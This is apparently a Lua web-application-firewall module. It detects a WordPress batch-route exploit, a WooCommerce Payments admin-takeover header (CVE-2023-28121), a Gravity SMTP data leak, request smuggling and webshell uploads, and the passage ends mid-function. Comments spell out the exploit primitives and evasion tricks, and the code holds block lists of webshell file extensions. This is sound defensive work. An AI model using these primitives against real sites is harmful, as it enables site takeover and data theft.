  -- whose PATH is "///". Keyed on the `path` key (not a bare "///") so a post/slug
  -- whose value happens to be `///` can't trip it. Tolerant of the colon spacing
  -- of both compact and pretty-printed JSON, and of a JSON-escaped slash (`\/`,
  -- a valid JSON spelling of `/` that WordPress's parser still routes to `///`) so
  -- the primer can't be hidden as "\/\/\/". `%\?` = an optional literal backslash.
  if s:find('path"%s*:%s*"%\\?/%\\?/%\\?/"') then
    return "DESYNC"
  end
  return nil
end

-- wp2shell, the shapes the two markers above miss. antalaktica.gr (rigel,
-- 2026-11-15) was taken through /?rest_route=/batch/v1 with bodies of
-- 2.7-3.1 MB: the payload sat past the 32 KB the edge reads
-- (waf_body_max_len), so neither marker was in view, and WordPress read the
-- whole body and answered 207. Imunify360's ModSecurity rule (rigel's
-- 008_i360_wordpress.conf, RSV 9.21, read 2026-12-08) let it through as well.
-- Its markers are the source for the logonly tags below: a nested batch
-- (`body[…]requests`), a sub-request path with `//` before `/`, `:` or the end,
-- and the batch route reached through a POST-body rest_route, `_method=POST`
-- or X-HTTP-Method-Override.
--   OVERSIZE        a POST to the core batch route (wp2shell_core_route, not
--                   any `batch/v1`) whose body the edge holds only in part
--                   (body_was_cut), or whose declared length is past the
--                   window on cfm.lua's deferred first pass. Rule 10042's:
--                   block, edge 403 with the ban held (a size, not a marker).
--                   With a wordpress_logged_in_ cookie and a REST nonce it is
--                   OVERSIZE:WP_LOGGED_IN and logonly: the block editor's
--                   widget save batches can be large, a visitor's never (the
--                   edge cannot check the cookie: a forged one plus a nonce
--                   and padding is the residual, and that one is recorded). A
--                   renamed login cookie, an Application Password client or
--                   another app's /…/batch/v1 gets the 403, no waf_security
--                   ban (the 403 flood counter still counts it).
--   DESYNC / SQLI   rule 10011's two markers in a FORM-encoded batch
--                   (`requests[0][path]=///`: WordPress reads the requests
--                   param from $_GET / $_POST too), read as PHP reads the fields.
--                   Block, as in JSON.
--   PATH_CONFUSION  any other sub-request path holding `//` before `/`, `:` or
--                   the end (before its query); `///` exactly is DESYNC.
--   NESTED          a batch inside a sub-request body: two `"requests":[` in
--                   the JSON, or a `requests[…][body][requests]` form field.
-- PATH_CONFUSION and NESTED are logonly in burn-in (forced in cfm_waf.lua:
-- WP2SHELL_BURNIN); promote them once the corpus shows no legit batch.
-- In a block: the chunk is at LuaJIT's 200 locals.
do
local W2S = { BURNIN = { PATH_CONFUSION = true, NESTED = true } }
_M.WP2SHELL_BURNIN = W2S.BURNIN

-- The route WordPress serves: the path / query gate above, or any rest_route
-- PHP registers from the body (WordPress reads public query vars from $_POST;
-- the query string is in `args`, which the gate above already reads).
-- `get_fields` is cfm_waf.check's shared php_request_fields getter
-- (PHP_FIELDS_WANT holds rest_route and _method).
function W2S.names_batch(m_lower, uri, args, body, headers, get_fields)
  if _wp2shell_is_batch_endpoint(uri, args) then return true end
  if m_lower ~= "post" or not body or body == "" then return false end
  -- A value is never split, and PHP leaves a multipart value undecoded: the
  -- word is there raw, or behind a %-escape in a urlencoded body. WordPress
  -- matches routes case-insensitively.
  if not (body:find("[bB][aA][tT][cC][hH]") or body:find("%", 1, true)) then return false end
  local f = request_fields(m_lower, args, body, headers, get_fields)
  for _, r in ipairs(f.rest_route or {}) do
    if has(normalize(r), "batch/v1") then return true end
  end
  return false
end

-- Is this request a POST to the batch route as WordPress serves it? A GET with
-- _method=POST in the QUERY (any spelling PHP registers; WP_REST_Server reads
-- only $_GET['_method']) or X-HTTP-Method-Override: POST is one.
W2S.METHOD_WANT = { _method = true }
function _M.wp2shell_batch_request(m_lower, uri, args, body, headers, get_fields)
  headers = headers or {}
  if not W2S.names_batch(m_lower, uri, args, body, headers, get_fields) then return false end
  if m_lower == "post" then return true end
  local ov = headers["x-http-method-override"] or headers["X-HTTP-Method-Override"]
  if lower(header_string(ov) or "") == "post" then return true end
  if not args or args == "" then return false end
  local f = _M.php_request_fields("get", args, "", {}, W2S.METHOD_WANT)
  for _, v in ipairs(f._method or {}) do
    if lower(v) == "post" then return true end
  end
  return false
end

-- Is the route exactly WordPress core's batch route? The gate above takes any
-- `batch/v1` (the exploit markers need nothing tighter); a size-only tag
-- (OVERSIZE) needs the route itself, or it refuses a plugin's
-- `/wp-json/acme-batch/v1/import`, a `/batch/v12` or a path that goes on past
-- it. Another app's own `/…/batch/v1` still matches (a custom prefix cannot
-- be told from it).
-- WordPress matches `^/batch/v1$` (case-insensitive) on rest_route with its
-- trailing slashes stripped (untrailingslashit); the path form ends in
-- `/batch/v1` (`/wp-json/batch/v1`, `/index.php/wp-json/batch/v1`, a
-- custom rest_url_prefix). Leading slashes are allowed: a superset.
function _M.wp2shell_core_route(m_lower, uri, args, body, headers, get_fields)
  if normalize(uri or ""):find("/batch/v1[/\\]*$") then return true end
  if (not args or args == "") and (m_lower ~= "post" or not body or body == "") then return false end
  local f = request_fields(m_lower, args, body, headers or {}, get_fields)
  for _, r in ipairs(f.rest_route or {}) do
    if normalize(r):find("^[/\\]*batch/v1[/\\]*$") then return true end
  end
  return false
end

-- A sub-request path WordPress would route oddly: DESYNC for the PoC's
-- primer, PATH_CONFUSION for any other `//` before `/`, `:` or the end.
function W2S.path_tag(p)
  if p == "///" then return "DESYNC" end
  local q = p:find("[?#]")
  local pp = q and p:sub(1, q - 1) or p
  if pp:find("//[/:]") or pp:sub(-2) == "//" then return "PATH_CONFUSION" end
  return nil
end

-- Every JSON `"path": "<value>"` string in s (lowercased, escapes as written:
-- a `\"` does not end the value), until fn returns a tag. Linear in s.
function W2S.json_paths(s, fn)
  local i, n = 1, #s
  while true do
    local _, b = s:find('"path"%s*:%s*"', i)
    if not b then return nil end
    local k = b + 1
    while k <= n do
      local q = s:find('[\\"]', k)
      if not q then k = n + 1; break end
      if s:byte(q) == 34 then k = q; break end
      k = q + 2
    end
    local tag = fn(s:sub(b + 1, k - 1))
    if tag then return tag end
    i = k + 1
  end
end

-- Rule 10042's tag for a batch request on the core route, or nil: OVERSIZE
-- when the edge did not hold the body whole, OVERSIZE:WP_LOGGED_IN (logonly)
-- for a login. `deferred`: cfm.lua's first pass over a body it hands the WAF
-- in a second pass (body is "" here, not cut); `unread`: the edge never read
-- it. cfm_waf.lua also asks it when a marker hit 10011 at a mode that does
-- not block, so 10042 stands alone.
function _M.wp2shell_oversize(m_lower, args, body, headers, cookie, deferred, unread)
  body, headers = body or "", headers or {}
  -- A login is the logged-in cookie by NAME plus a REST nonce: WordPress
  -- drops cookie auth from a REST request without one (rest_cookie_check_
  -- errors) and refuses a bad one, and the block / widget editors always send
  -- X-WP-Nonce. A forged cookie alone is anonymous to WordPress, so it must
  -- not turn OVERSIZE into a log line.
  local logged_in = cookie ~= nil and (";" .. cookie):find(";%s*wordpress_logged_in_[%w]*=") ~= nil
  if logged_in then
    local n = header_string(headers["x-wp-nonce"] or headers["X-WP-Nonce"])
    logged_in = (n ~= nil and n ~= "")
      or (type(args) == "string" and ("&" .. args):find("&_wpnonce=[^&]") ~= nil)
  end
  local cl_raw = headers["content-length"] or headers["Content-Length"]
  local cl = tonumber(header_string(cl_raw) or "")
  local cut = false
  if deferred then
    cut = cl ~= nil and cl > AUTH_BODY_CUT
  elseif m_lower == "post" then
    cut = unread or body_was_cut(body, headers)
  else
    -- A GET / PUT / PATCH the gate took as a POST (_method, X-HTTP-Method-
    -- Override): WordPress reads its body from php://input whatever the
    -- method, while the edge reads none of a GET's and only part of a PUT's.
    -- Any declared body the edge did not hold whole is cut; a query-only GET
    -- (no Content-Length, no Transfer-Encoding) is not.
    local te = headers["transfer-encoding"] or headers["Transfer-Encoding"]
    cut = unread or te ~= nil or (cl ~= nil and cl > #body) or #body >= AUTH_BODY_CUT
  end

  if not cut then return nil end
  return logged_in and "OVERSIZE:WP_LOGGED_IN" or "OVERSIZE"
end

-- The tag for a batch request (wp2shell_batch_request is true) that
-- detect_cve_wp2shell(nab) did not flag. The exploit's markers first (a
-- form-encoded DESYNC / SQLI in what the edge holds), then OVERSIZE (only on
-- the core route, `core` = wp2shell_core_route), then the burn-in ones.
-- `deferred`: cfm.lua's first pass over a body it hands the WAF in a second
-- pass (body is "" here, not cut); `unread`: the edge never read it.
function _M.detect_cve_wp2shell_shape(m_lower, args, body, headers, cookie, nab, deferred, unread, core)
  body, headers, nab = body or "", headers or {}, nab or ""
  local ov = core and _M.wp2shell_oversize(m_lower, args, body, headers, cookie, deferred, unread) or nil

  -- The requests param as form fields (query, urlencoded or multipart body),
  -- read through the PHP field reader's own walk.
  local block_tag, soft_tag
  each_request_field(m_lower, args, body, headers, function(k, v, _, enc)
    if block_tag then return end
    local lk = lower(k):gsub("^ +", "")
    -- The requests param itself: PHP's base name `requests`, then `[`.
    if lk:sub(1, 9) ~= "requests[" then return end
    if lk:find("^requests%[[^%]]*%]%[body%]%[requests%]") then soft_tag = soft_tag or "NESTED" end
    -- A sub-request's own path, `requests[<i>][path]`: not a `[path]` deeper
    -- in its body, and not an array (PHP drops what follows `]` unless `[`).
    local _, e = lk:find("^requests%[[^%]]*%]%[path%]")
    if e and lk:sub(e + 1, e + 1) ~= "[" then
      local pv = lower(enc and _form_unescape(v) or v)
      if _wp2shell_sqli_in_author_param(pv) then block_tag = "SQLI"; return end
      local t = W2S.path_tag(pv)
      if t == "DESYNC" then block_tag = t
      elseif t then soft_tag = soft_tag or t end
    end
  end)
  if block_tag then return block_tag end
  if ov then return ov end
  if soft_tag then return soft_tag end

  -- JSON: the paths, then a second `"requests":[` (a nested batch, or a
  -- duplicate key: PHP's json_decode keeps the last one).
  local t = W2S.json_paths(nab, function(p)
    local pt = W2S.path_tag(p)
    return pt == "PATH_CONFUSION" and pt or nil
  end)
  if t then return t end
  local c = 0
  for _ in nab:gmatch('"requests"%s*:%s*%[') do
    c = c + 1
    if c >= 2 then return "NESTED" end
  end
  return nil
end
end

-- [CVE] WooCommerce Payments (woocommerce-payments 4.8.0–5.6.1) unauthenticated
-- authentication bypass -> privilege escalation. CVE-2023-28121 (CVSS 9.8,
-- mass-exploited since Jul 2023).
--
-- determine_current_user_for_platform_checkout() trusts the
-- `X-WCPAY-Platform-Checkout-User` request header and returns its value as the
-- CURRENT USER ID with no validation. An unauthenticated attacker sets it to `1`
-- and then drives any privileged action as that admin — the public PoC
-- (rcesecurity patch-diff) POSTs /wp-json/wp/v2/users with roles=[administrator]
-- to mint a fresh admin account.
--
-- The header is the ENTIRE exploit primitive and is set only server-side by
-- WCPay's own WooPay / platform-checkout infrastructure — a browser or external
-- client never sends it. So keying on header PRESENCE (any value, any method,
-- any path) is the canonical near-zero-FP virtual patch (Wordfence / Patchstack
-- ship the same shape). We deliberately do NOT gate on the WP logged-in cookie:
-- the header alone is already never-legit, and a cookie gate would only hand the
-- attacker a trivial bypass (append a junk wordpress_logged_in_ cookie) for zero
-- FP gain. Header keys arrive lowercased from ngx.req.get_headers(); the extra
-- casings cover a raw/test table. Collateral note: a site that genuinely runs
-- WooPay receives this header from WooPay's servers — exempt those source nets
-- with waf_security ALLOW_NETS rather than un-arming the family.
function _M.detect_cve_woocommerce_payments(headers)
  headers = headers or {}
  if headers["x-wcpay-platform-checkout-user"]
     or headers["X-WCPAY-Platform-Checkout-User"]
     or headers["X-Wcpay-Platform-Checkout-User"] then
    return "PLATFORM_CHECKOUT_HDR"
  end
  return nil
end

-- [CVE] Gravity SMTP (gravitysmtp <= 2.1.4) unauthenticated sensitive-information
-- exposure via REST API. CVE-2026-4020 (CVSS 7.5).
--
-- The plugin registers the REST route /gravitysmtp/v1/tests/mock-data with a
-- permission_callback that unconditionally returns `true`. An unauthenticated
-- request (the PoC appends ?page=gravitysmtp-settings) makes
-- register_connector_data() populate the full System Report — ~365 KB of JSON
-- leaking PHP/DB/server versions, absolute paths, active plugins/theme, DB table
-- names, and any configured connector API keys/tokens.
--
-- Key on the plugin-unique REST route, matched in EITHER permalink form (pretty
-- `/wp-json/gravitysmtp/v1/tests/mock-data` in the URI, or plain
-- `/?rest_route=/gravitysmtp/v1/tests/mock-data` where the route rides in args).
-- It's a `tests/mock-data` endpoint external visitors never hit; the only legit
-- caller is the plugin's own settings screen, which runs in wp-admin and so
-- carries the WP logged-in cookie — gate on its ABSENCE (forgeable FP-reduction
-- heuristic, per the fleet spec, not a security control), exactly like the Post
-- SMTP detector. All methods (permission_callback=true accepts any). Ref: WPScan
-- / Patchstack CVE-2026-4020, atomicedge PoC.
function _M.detect_cve_gravity_smtp(uri, args, cookie)
  -- Cheap prefilter FIRST — this runs on every request. The plugin slug is a
  -- literal even in the %2f-slash evasion below (only the SLASHES are encoded),
  -- and WordPress routes the REST namespace case-sensitively, so a case-sensitive
  -- substring test is exact and lets us skip the normalize() url-decode+lower on
  -- the ~99.99% of requests that never mention the plugin (the post_smtp detector
  -- uses the same case-sensitive-args-prefilter trick to stay off the hot path).
  if not (has(uri or "", "gravitysmtp") or has(args or "", "gravitysmtp")) then
    return nil
  end
  -- normalize = url-decode x2 + lower, so an encoded plain-permalink form
  -- (?rest_route=%2fgravitysmtp%2fv1%2ftests%2fmock-data, which WordPress still
  -- routes to the same controller) can't dodge the literal route match.
  local scope = normalize((uri or "") .. "&" .. (args or ""))
  if not has(scope, "gravitysmtp/v1/tests/mock-data") then return nil end
  if has(lower(cookie or ""), "wordpress_logged_in_") then return nil end
  return "MOCK_DATA"
end

-- [top-10c] HTTP request smuggling – verb embedded in args / body.
-- Source: uusec http-request-smuggling.lua.
-- Attackers embed a second HTTP request line inside a parameter value to inject
-- a request past a frontend proxy.  Matches: VERB<space>PATH<space>HTTP/N
-- HTTP methods whose "VERB <path> HTTP/n" shape inside a parameter value
-- signals a smuggled request line. Module-scope (not rebuilt per call). Lua
-- patterns have no `(a|b|c)` alternation, so each verb is tested at a word
-- boundary rather than in a fake alternation group. [audit F12]
local SMUG_VERBS = {
  "get", "post", "head", "put", "delete", "options", "patch", "connect",
  "trace", "track", "propfind", "proppatch", "mkcol", "copy", "move",
  "lock", "unlock",
}

function _M.detect_http_smuggling(args, body)
  local function smug_check(s)
    if not s or s == "" then return nil end
    -- Lowercase FIRST. A smuggled request line is normally "GET /x HTTP/1.1"
    -- (uppercase), so the old case-sensitive " http/" prefilter never matched
    -- — the rule was doubly dead (case + the `|` alternation below). [F12]
    local sl = lower(s)
    if not (has(sl, " http/") or has(sl, "%20http/") or has(sl, "+http/")) then
      return nil
    end
    -- "VERB <path> HTTP/n" where VERB is a known method at a word boundary.
    -- Only runs on the rare strings that passed the http/ gate above, so the
    -- per-verb find loop is negligible.
    for _, verb in ipairs(SMUG_VERBS) do
      -- Require the request-target to start with "/" (origin-form, the form a
      -- smuggled line takes inside a param). This rejects English prose such
      -- as "connect to http/2" / "options for http/2" where the middle token
      -- is a word, not a path — a genuine FP source at logonly. [review F12]
      local pat = "%f[%a]" .. verb .. "%s+/[^%s]*%s+http/%d"
      local init = 1
      while true do
        local s_pos, e_pos = sl:find(pat, init)
        if not s_pos then break end
        -- Pasted-access-log carve-out [FP 2026-07-21]: support tickets, forum
        -- posts and CMS articles routinely quote combined/common-log lines —
        --   1.2.3.4 - - [21/Jul/2026:11:36:13 +0300] "GET /x HTTP/1.1" 200 26307
        -- which IS a literal request line inside a body. The log fingerprint
        -- is unambiguous: the line sits in double quotes AND is immediately
        -- followed by a 3-digit status. Skip that occurrence only — a bare
        -- smuggled line (the actual attack shape) has neither. Raw quotes
        -- only (the FP surface is multipart/raw bodies); a %22-encoded paste
        -- inside args still flags — extend here if that ever bites.
        local quoted = s_pos > 1 and sl:sub(s_pos - 1, s_pos - 1) == '"'
        local log_tail = sl:find('^[%d%.]*"%s+%d%d%d%f[%D]', e_pos + 1) ~= nil
        if not (quoted and log_tail) then
          return "SMUG_" .. verb:upper()
        end
        init = e_pos + 1
      end
    end
    return nil
  end

  local t = smug_check(args)
  if t then return t end
  t = smug_check(body)
  if t then return t end
  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- RESEARCH ADDITIONS – UPLOAD CHECKS (multipart body)
-- ─────────────────────────────────────────────────────────────────────────────

-- [top-4a] Webshell extension in multipart upload filename.
-- Source: uusec upload-file-name-filtering.lua (extended).
-- Key shared-hosting additions: user.ini (per-dir PHP config override),
-- php.ini, .htaccess, .env – all can reconfigure execution without needing
-- a direct .php upload.
-- Checks quoted, single-quoted, and unquoted Content-Disposition filenames.
-- One piece of each bad_fname matcher below (a matcher's name holds its piece:
-- `.phtml?` and `.pht` hold `.pht`, `.php[%d]*` holds `.php`, `.aspx?`
-- `.asp`, `.asax?` `.asa`, `.jspx?` `.jsp`). A new matcher adds its piece
-- here, or bad_fname never reaches it (cfm_waf_upload_fname_pieces_test.lua).
-- (On _M, not a local: this chunk is at Lua's 200-local limit.)
_M.UPLOAD_FNAME_PIECES = {
  "user.ini", "php.ini", ".htaccess", ".htpasswd", ".env", "web.config",
  ".php", ".pht", ".phar", ".asp", ".asa", ".asmx", ".ascx", ".jsp", ".cer",
  ".cdx", ".war", ".class", ".exe", ".sh", ".cgi", ".pl",
}
function _M.detect_upload_filename(body, headers)
  if not body or body == "" then return nil end

  headers = headers or {}
  local ct = lower(headers["content-type"] or headers["Content-Type"] or "")
  if not has(ct, "multipart/form-data") then return nil end

  local pieces = _M.UPLOAD_FNAME_PIECES
  local function bad_fname(fname)
    fname = lower(fname or "")
    -- HTML entity decode (basic)
    fname = fname:gsub("&#(%d+);", function(n)
      local c = tonumber(n)
      if c and c < 128 then return string.char(c) end
      return ""
    end)

    -- Special full-name matches (shared hosting critical paths). Anchored like
    -- the extension matchers below: the name must be followed by a non-word
    -- character (`.env.local`, `.htaccess.bak`, a path separator) or the end,
    -- so `.env` no longer matches `Q3.environmental-report.pdf` or
    -- `x.envelope.png` — rule 401 is block + autoblock-armed, and a mid-word
    -- match banned a legitimate uploader for 6 h (edge Lua sweep 2026-10-09).
    -- `.env`, `user.ini`, `php.ini` and `web.config` must also be preceded by
    -- the start or a non-alphanumeric character (`superuser.ini` is not
    -- user.ini; PHP reads only the exact name). The checks also read a copy
    -- URL-decoded once (`x%2f.env`, `%2ehtaccess`): an app that URL-decodes a
    -- client file name before taking its basename gets `.env` from it.
    -- The raw name is read too: `.htaccess%41` stays as written to PHP.
    local sn = url_decode_once(fname)
    -- Every matcher below needs one of these pieces, as is, in fname or sn:
    -- without any, none can match (a quick out for the usual image or PDF;
    -- the ~50 matchers cost ~10 us per name, a many-part body thousands).
    local any = false
    for i = 1, #pieces do
      local piece = pieces[i]
      if fname:find(piece, 1, true) or (sn ~= fname and sn:find(piece, 1, true)) then
        any = true; break
      end
    end
    if not any then return nil end
    local function named1(t, n) return t:find(n .. "[^%w]") or t:find(n .. "$") end
    local function named(n) return named1(fname, n) or (sn ~= fname and named1(sn, n)) end
    local function whole(n) return named("^" .. n) or named("[^%w]" .. n) end
    if whole("user%.ini")   then return "user.ini" end
    if whole("php%.ini")    then return "php.ini" end
    if named("%.htaccess")  then return ".htaccess" end
    if named("%.htpasswd")  then return ".htpasswd" end
    if whole("%.env")       then return ".env" end
    if whole("web%.config") then return "web.config" end

    -- Extension checks: match anywhere in filename to catch double-extensions
    if fname:match("%.php[%d]*[^%w]") or fname:match("%.php[%d]*$") then return "php" end
    -- PHP alt-handlers Apache/LiteSpeed commonly map to the engine: .phtml/.phtm
    -- and the bare .pht slip past the .php[%d]* matcher above, so they join the
    -- block-tier set. (.phtml is also Magento's server-side template extension,
    -- but templates ship via code/FTP, not a web-form upload, so a multipart
    -- .phtml upload is still overwhelmingly an attack.)
    -- NOTE: SSI pages (.shtml/.shtm) are deliberately NOT blocked here. They are
    -- a first-class *static* file type on cPanel (`AddHandler server-parsed`),
    -- so a customer uploading legit .shtml pages through a web file manager would
    -- be blocked AND (rule 401 being autoblock-armed) earn a 6h nft IP ban — an
    -- FP that outweighs the SSI-exec risk (usually off via IncludesNOEXEC, and
    -- no .shtml appeared in any captured upload sample). Revisit with a
    -- content-based SSI-exec check if that threat ever shows up in the wild.
    if fname:match("%.phtml?[^%w]") or fname:match("%.phtml?$") then return "phtml" end  -- .phtm/.phtml, anchored (no x.phtmz overmatch)
    if fname:match("%.pht[^%w]") or fname:match("%.pht$") then return "pht" end
    -- Anchored exactly like the .php/.phtml/.pht matchers above: the extension
    -- must be followed by a non-word char (a further ".ext", a separator) or
    -- end-of-string, so `shell.phar` and the `shell.phar.jpg` double-extension
    -- are caught while the extension appearing as a mid-word SUBSTRING is not.
    -- These were previously unanchored (`fname:match("%.phar")` etc.), and rule
    -- 401 is block + autoblock-armed (6h nft ban) — so a mid-word match banned a
    -- legitimate uploader's IP: `.phar`⊂`company.pharma.pdf`,
    -- `.asp`⊂`trip.aspen.jpg`, `.asa`⊂`team.asana.csv`,
    -- `.jsp`⊂`vendor.jspdf.min.js`, `.cer`⊂`vase.ceramic.jpg`. The `.cer[^t]`
    -- guard (kept `.cert` certificates out) is subsumed by `[^%w]`, since 't' is
    -- a word char.
    if fname:match("%.phar[^%w]")  or fname:match("%.phar$")  then return "phar" end
    if fname:match("%.aspx?[^%w]") or fname:match("%.aspx?$") then return "asp" end
    if fname:match("%.asax?[^%w]") or fname:match("%.asax?$") then return "asa" end
    if fname:match("%.asmx[^%w]")  or fname:match("%.asmx$")  then return "asmx" end
    if fname:match("%.ascx[^%w]")  or fname:match("%.ascx$")  then return "ascx" end
    if fname:match("%.jspx?[^%w]") or fname:match("%.jspx?$") then return "jsp" end
    if fname:match("%.cer[^%w]")   or fname:match("%.cer$")   then return "cer" end
    if fname:match("%.cdx[^%w]")   or fname:match("%.cdx$")   then return "cdx" end
    if fname:match("%.war$")    then return "war" end
    if fname:match("%.class$")  then return "class" end
    if fname:match("%.exe$")    then return "exe" end
    if fname:match("%.sh$")     then return "sh" end
    if fname:match("%.cgi$")    then return "cgi" end
    if fname:match("%.pl$")     then return "pl" end

    return nil
  end

  -- The Content-Disposition parameter name is case-INSENSITIVE per RFC
  -- 2183/7578, and PHP's rfc1867 parser compares it with strcasecmp — so
  -- `FileName`, `FILENAME`, `fileName` are all honoured by the backend. The
  -- token must therefore be matched case-insensitively (Lua patterns have no
  -- `i` flag), or a capitalised parameter name skips extraction entirely and
  -- every matcher above with it (webshell delivered as `FileName="shell.php"`).
  local FN = "[Ff][Ii][Ll][Ee][Nn][Aa][Mm][Ee]"

  -- Match double-quoted, single-quoted, and unquoted filename= values
  for fname in body:gmatch(FN .. '%s*=%s*"([^"]+)"') do
    local hit = bad_fname(fname)
    if hit then return "UPLOAD_FNAME:" .. hit .. ":" .. fname:sub(1, 64), "quoted", fname end
  end
  for fname in body:gmatch(FN .. "%s*=%s*'([^']+)'") do
    local hit = bad_fname(fname)
    if hit then return "UPLOAD_FNAME:" .. hit .. ":" .. fname:sub(1, 64), "single", fname end
  end
  for fname in body:gmatch(FN .. "%s*=%s*([^%s;\"'][^%s;\"']*)") do
    local hit = bad_fname(fname)
    if hit then return "UPLOAD_FNAME:" .. hit .. ":" .. fname:sub(1, 64), "bare", fname end
  end

  -- RFC 5987 / RFC 6266 extended parameter: `filename*=charset'lang'value`,
  -- where value is percent-encoded. ASP.NET/IIS (ContentDispositionHeaderValue
  -- FileNameStar) honour it, so `.aspx/.asmx/.ascx/.asa/.asax/.cer/.cdx` (or any
  -- handler) can be delivered this way and skip the three matchers above — those
  -- require `filename` directly before `=`, but here a `*` sits between. Strip
  -- the optional charset'lang' prefix and percent-decode ('+' is literal in an
  -- ext-value, NOT space) before checking. A double-decode is not needed: the
  -- server decodes the ext-value exactly once, so a `%252e` never becomes a dot
  -- on the backend either.
  for raw in body:gmatch(FN .. "%s*%*%s*=%s*([^%s;\r\n\"]+)") do
    local v = raw:match("^[^']*'[^']*'(.*)$") or raw
    v = url_decode_once(v)
    local hit = bad_fname(v)
    if hit then return "UPLOAD_FNAME:" .. hit .. ":" .. v:sub(1, 64), "star", v end
  end

  -- Backstop for PHP's lenient quote parsing (php_ap_getword_conf, shared by
  -- cPanel/LiteSpeed lsphp): it honours a `\"` escaped quote and even an
  -- UNTERMINATED opening quote, so `filename="a\".php"` and `filename="a.php`
  -- <CRLF> both deliver a `.php` file that the precise quote patterns above
  -- under-read (they stop at the first inner `"` / need a closing `"`). Capture
  -- the whole value to end-of-Content-Disposition-line and let bad_fname's
  -- anchored matchers decide — the required leading dot plus the `[^%w]`/`$`
  -- extension anchoring keeps benign values (a trailing quote, `;`, junk) from
  -- tripping. Runs only after the precise patterns miss, so normal uploads keep
  -- their clean forensic echo. `%*?` also covers a raw (un-decoded) `filename*=`.
  for raw in body:gmatch(FN .. "%s*=%s*([^\r\n]+)") do
    local hit = bad_fname(raw)
    if hit then return "UPLOAD_FNAME:" .. hit .. ":" .. raw:sub(1, 64), "line", raw end
  end
  for raw in body:gmatch(FN .. "%s*%*%s*=%s*([^\r\n]+)") do
    local hit = bad_fname(raw)
    if hit then return "UPLOAD_FNAME:" .. hit .. ":" .. raw:sub(1, 64), "starline", raw end
  end

  -- And every filename PHP itself registers (each_multipart_field, the
  -- oracle-checked rfc1867 reader): a header line with no `:` continues the
  -- one before it, so `filename="shell.p` CRLF `hp"` is `shell.php` to PHP,
  -- and `file` CRLF `name="shell.php"` is a `filename=` parameter; the
  -- matchers above read one line at a time and saw neither.
  for _, f in ipairs(php_file_parts(body, php_content_type(headers))) do
    local hit = bad_fname(f[1])
    if hit then return "UPLOAD_FNAME:" .. hit .. ":" .. f[1]:sub(1, 64), "php", f[1] end
  end
  return nil
end

-- What cfm-edge's rule 401 says of a name is its kind: this is the Lua's own tag
-- in the engine's words (UPLOAD_FNAME:.htaccess:<name> = UPLOAD_FNAME_HTACCESS).
function _M.upload_filename_kind(tag)
  local kind = tag and tag:match("^UPLOAD_FNAME:%.?([^:]+):")
  return kind and "UPLOAD_FNAME_" .. kind:upper():gsub("%.", "_") or tag
end

-- [top-4c] Webshell PHP file hidden INSIDE an uploaded ZIP archive.
-- Vector (2026-07 Joomla mass-defacement "ANTONKILL"): com_sppagebuilder
-- `asset.uploadCustomIcon` (and sibling asset/media endpoints) accept a .zip and
-- extract it server-side. A webshell `.php` compressed inside that zip is
-- invisible to every existing upload check:
--   * detect_upload_filename (401) sees only the OUTER multipart filename
--     (`ico*.zip` — an allowed extension);
--   * detect_upload_content  (402) scans for a literal `<?php`, but the PHP
--     bytes are DEFLATE-compressed inside the zip, so the tag never appears;
--   * ClamAV extracts and scans, but the payload is obfuscated → signature miss.
-- The one thing the attacker cannot hide is the archive DIRECTORY: a ZIP stores
-- every entry's filename in CLEARTEXT (only the file *data* is compressed). We
-- scan the multipart body for local file headers (`PK\3\4`, name at +30) AND
-- central-directory headers (`PK\1\2`, name at +46 — this is the name PHP's
-- ZipArchive::extractTo actually writes, so a benign-local / malicious-central
-- name mismatch is caught too), and flag PHP-executable / handler-override
-- entries. Obfuscation-proof: it keys on the entry NAME, never the content.
-- The detector itself is endpoint-agnostic (it just answers "does this upload
-- body carry a PHP-named zip entry?"). Callers MUST gate it on a POSITIVE
-- media-asset allowlist (is_php_hostile_asset_upload) — a php-bearing zip is
-- legitimate for the whole plugin/theme/extension/backup ecosystem, so it may
-- only be treated as malicious on endpoints that exist to receive media assets.
local function _zip_entry_bad_ext(name)
  -- `name` must already be lowercased. Kept intentionally tight (no
  -- .asp/.jsp/.exe): the threat is a PHP webshell / handler dropped into a
  -- Joomla/WP tree, plus the two config files that make a dir execute PHP.
  if name == "" then return nil end
  -- %d* (not %d?) so multi-digit MultiPHP handler extensions are caught:
  -- .php56 / .php70 / .php74 / .php80 / .php81 execute on cPanel/Plesk MultiPHP
  -- hosts. (2026-07 SP Page Builder drop hid its webshell as fonts/kamley.php56.)
  if name:match("%.php%d*$")  or name:match("%.php%d*[^%w]")  then return "PHP" end
  if name:match("%.phtml?$")  or name:match("%.phtml?[^%w]")  then return "PHTML" end
  if name:match("%.pht$")     or name:match("%.pht[^%w]")     then return "PHT" end
  if name:match("%.phar$")    or name:match("%.phar[^%w]")    then return "PHAR" end
  if name:match("%.phps$")    or name:match("%.phps[^%w]")    then return "PHPS" end
  if name:match("%.htaccess$")   or name:match("%.htaccess[^%w]")   then return "HTACCESS" end
  if name:match("%.user%.ini$")  or name:match("%.user%.ini[^%w]")  then return "USERINI" end
  return nil
end

-- _zip_entry_bad_ext over every name range of one string, indexed once:
-- returns bad(a, b), true iff _zip_entry_bad_ext(lb:sub(a, b)) is non-nil, in
-- O(log n). Zip headers can overlap (a fake `PK\3\4` every 11 bytes, each
-- naming 512 bytes): matching every name was ~3 000 lowercase-and-14-pattern
-- passes over 512 bytes, ~0.4 s of worker CPU per 32 KB request. Each place
-- a bad extension can start (a `.p` / `.h` / `.u`) is classified once:
--   * T, the first name end b at which it is bad through a `[^%w]` pattern
--     (the byte after the extension is in the name and not alphanumeric);
--   * the name ends at which it is bad through a `$` pattern (the name ends
--     inside or at the end of the extension), kept per end as the largest
--     start (`tail[b]`).
-- A name [a, b] is bad iff tail[b] >= a, or some start m >= a has T <= b
-- (a suffix minimum over the starts).
local function zip_bad_index(lb)
  local n = #lb
  local ms, ts, tail = {}, {}, {}
  local function nonword(i)
    local c = lb:byte(i)
    return c ~= nil and not ((c >= 48 and c <= 57) or (c >= 65 and c <= 90) or (c >= 97 and c <= 122))
  end
  local p = lb:find("%.[phu]")
  while p do
    local T = math.huge
    local function at_end(b) if not tail[b] or tail[b] < p then tail[b] = p end end
    local function then_nonword(i) if nonword(i) and i < T then T = i end end
    if lb:find("^%.ph", p) then
      local e = lb:match("^%.php%d*()", p)          -- %.php%d*
      if e then
        for b = p + 3, e - 1 do at_end(b) end
        then_nonword(e)
      end
      if lb:find("^%.phtm", p) then                  -- %.phtml?
        at_end(p + 4)
        if lb:byte(p + 5) == 108 then at_end(p + 5); then_nonword(p + 6) else then_nonword(p + 5) end
      end
